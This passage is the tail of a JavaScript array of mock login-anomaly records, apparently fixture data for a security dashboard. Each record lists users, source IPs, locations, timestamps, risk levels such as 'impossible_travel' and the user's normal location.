  { endpointId: 'EP-010', user: 'm.patel', sourceIP: '91.234.33.120', country: 'Ukraine', city: 'Kyiv', timestamp: '2026-02-16T08:10:00Z', riskLevel: 'high', normalLocation: 'Bengaluru, IN' },
  { endpointId: 'EP-060', user: 'ceo.kumar', sourceIP: '103.77.12.88', country: 'Vietnam', city: 'Ho Chi Minh', timestamp: '2026-02-15T23:00:00Z', riskLevel: 'medium', normalLocation: 'Delhi, IN' },
  { endpointId: 'EP-100', user: 'y.tanaka', sourceIP: '45.33.32.156', country: 'United States', city: 'San Francisco', timestamp: '2026-02-16T06:00:00Z', riskLevel: 'low', normalLocation: 'Tokyo, JP' },
  { endpointId: 'EP-104', user: 'c.rossi', sourceIP: '196.52.43.88', country: 'South Africa', city: 'Johannesburg', timestamp: '2026-02-15T17:30:00Z', riskLevel: 'impossible_travel', normalLocation: 'Milan, IT' },
  { endpointId: 'EP-005', user: 'l.martinez', sourceIP: '154.12.88.200', country: 'Nigeria', city: 'Lagos', timestamp: '2026-02-14T09:50:00Z', riskLevel: 'high', normalLocation: 'Mexico City, MX' },
  { endpointId: 'EP-023', user: 'v.popov', sourceIP: '37.120.222.100', country: 'Romania', city: 'Bucharest', timestamp: '2026-02-16T02:15:00Z', riskLevel: 'medium', normalLocation: 'London, UK' },
];
